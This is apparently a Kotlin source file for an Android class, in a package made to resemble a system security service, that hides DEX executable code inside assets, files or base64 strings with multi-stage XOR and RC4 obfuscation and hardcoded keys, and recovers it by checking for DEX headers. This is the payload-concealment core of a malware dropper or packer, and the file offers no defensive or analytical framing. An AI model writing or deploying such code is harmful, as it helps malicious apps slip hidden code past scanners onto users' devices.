package com.android.security.services.plugin

import android.content.Context
import android.util.Log
import java.io.File
import java.security.SecureRandom

class PayloadExtractor(private val context: Context) {

    companion object {
        private fun b(vararg ints: Int) = ByteArray(ints.size) { i -> ints[i].toByte() }

        private val STAGE_KEYS = listOf(
            b(0x13, 0x37, 0x42, 0x69, 0xAB, 0xCD, 0xEF, 0x01),
            b(0xDE, 0xAD, 0xBE, 0xEF, 0xCA, 0xFE, 0xBA, 0xBE),
            b(0x77, 0x88, 0x99, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE)
        )

        private const val STAGES = 3
        private const val TAG = "PayloadExtractor"
    }

    data class ExtractedPayload(
        val dexBytes: ByteArray,
        val metadata: Map<String, String>,
        val stagesDecoded: Int
    )

    fun extractFromAsset(assetName: String, xorKey: ByteArray? = null): ExtractedPayload? {
        return try {
            val inputStream = context.assets.open(assetName)
            val rawBytes = inputStream.readBytes()
            inputStream.close()
            extractBytes(rawBytes, xorKey)
        } catch (e: Exception) {
            Log.e(TAG, "Asset extraction failed: ${e.message}")
            null
        }
    }

    fun extractFromFile(file: File, xorKey: ByteArray? = null): ExtractedPayload? {
        return try {
            val rawBytes = file.readBytes()
            extractBytes(rawBytes, xorKey)
        } catch (e: Exception) {
            Log.e(TAG, "File extraction failed: ${e.message}")
            null
        }
    }

    fun extractFromBase64(b64Payload: String, xorKey: ByteArray? = null): ExtractedPayload? {
        return try {
            val rawBytes = android.util.Base64.decode(b64Payload, android.util.Base64.NO_WRAP)
            extractBytes(rawBytes, xorKey)
        } catch (e: Exception) {
            Log.e(TAG, "Base64 extraction failed: ${e.message}")
            null
        }
    }

    fun embedPayload(dexBytes: ByteArray, xorKey: ByteArray? = null): ByteArray {
        var data = dexBytes
        // Apply stages in reverse (first stage applied last during extraction)
        for (i in (STAGES - 1) downTo 0) {
            val key = xorKey?.let { deriveStageKey(it, i) } ?: STAGE_KEYS[i]
            data = xorTransform(rc4Transform(data, key, reverse = true), key)
        }
        return data
    }

    private fun extractBytes(data: ByteArray, xorKey: ByteArray?): ExtractedPayload? {
        var current = data
        val metadata = mutableMapOf<String, String>()
        var stagesDecoded = 0

        for (i in 0 until STAGES) {
            try {
                val key = xorKey?.let { deriveStageKey(it, i) } ?: STAGE_KEYS[i]

                // Stage 1: XOR deobfuscation
                val afterXor = xorTransform(current, key)

                // Check magic bytes to decide if more stages needed
                if (isValidDexHeader(afterXor)) {
                    current = afterXor
                    stagesDecoded = i + 1
                    break
                }

                // Stage 2: RC4 decryption
                val afterRc4 = rc4Transform(afterXor, key, reverse = false)

                if (isValidDexHeader(afterRc4)) {
                    current = afterRc4
                    stagesDecoded = i + 1
                    break
                }

                // Try stripping metadata header
                val stripped = stripMetadataHeader(afterRc4)
                if (stripped != null && isValidDexHeader(stripped)) {
                    current = stripped
                    stagesDecoded = i + 1
                    break
                }

                current = afterRc4
                stagesDecoded = i + 1
            } catch (_: Exception) {
                break
            }
        }

        if (!isValidDexHeader(current)) {
            Log.w(TAG, "Extracted data is not a valid DEX after $stagesDecoded stages")
            return null
        }

        return ExtractedPayload(
            dexBytes = current,
            metadata = metadata,
            stagesDecoded = stagesDecoded
        )
    }

    private fun deriveStageKey(baseKey: ByteArray, stage: Int): ByteArray {
        val result = baseKey.copyOf()
        for (i in result.indices) {
            result[i] = (result[i].toInt() xor (stage * 0x1F) xor (i * 7)).toByte()
        }
        return result
    }

    fun xorTransform(data: ByteArray, key: ByteArray): ByteArray {
        val result = ByteArray(data.size)
        for (i in data.indices) {
            result[i] = (data[i].toInt() xor key[i % key.size].toInt()).toByte()
        }
        return result
    }

    fun rc4Transform(data: ByteArray, key: ByteArray, reverse: Boolean): ByteArray {
        val s = IntArray(256) { it }
        var j = 0
        for (i in 0 until 256) {
            j = (j + s[i] + (key[i % key.size].toInt() and 0xFF)) % 256
            val tmp = s[i]
            s[i] = s[j]
            s[j] = tmp
        }

        val result = ByteArray(data.size)
        var i = 0
        j = 0
        for (idx in data.indices) {
            i = (i + 1) % 256
            j = (j + s[i]) % 256
            val tmp = s[i]
            s[i] = s[j]
            s[j] = tmp
            val k = s[(s[i] + s[j]) % 256]
            result[idx] = (data[idx].toInt() xor k).toByte()
        }
        return result
    }

    private fun isValidDexHeader(data: ByteArray): Boolean {
        return data.size >= 8 &&
                data[0] == 0x64.toByte() && // 'd'
                data[1] == 0x65.toByte() && // 'e'
                data[2] == 0x78.toByte() && // 'x'
                data[3] == 0x0A.toByte() && // '\n'
                data[4] == 0x30.toByte() && // '0'
                data[5] == 0x33.toByte() && // '3'
                data[6] == 0x35.toByte() && // '5'
                data[7] == 0x00.toByte()    // '\0'
    }

    private fun stripMetadataHeader(data: ByteArray): ByteArray? {
        if (data.size < 12) return null
        val magic = byteArrayOf(0x50, 0x48.toByte(), 0x4D.toByte(), 0x42.toByte()) // PHMB
        if (data[0] != magic[0] || data[1] != magic[1] || data[2] != magic[2] || data[3] != magic[3]) return null

        val metaLen = ((data[4].toInt() and 0xFF) shl 24) or
                ((data[5].toInt() and 0xFF) shl 16) or
                ((data[6].toInt() and 0xFF) shl 8) or
                (data[7].toInt() and 0xFF)

        if (metaLen <= 0 || metaLen >= data.size - 8) return null
        return data.copyOfRange(8 + metaLen, data.size)
    }

    fun generateEmbedScript(dexBytes: ByteArray, outputName: String = "payload.bin"): ByteArray {
        return embedPayload(dexBytes)
    }

    fun generateXorKey(): ByteArray {
        val random = SecureRandom()
        val key = ByteArray(32)
        random.nextBytes(key)
        return key
    }
}
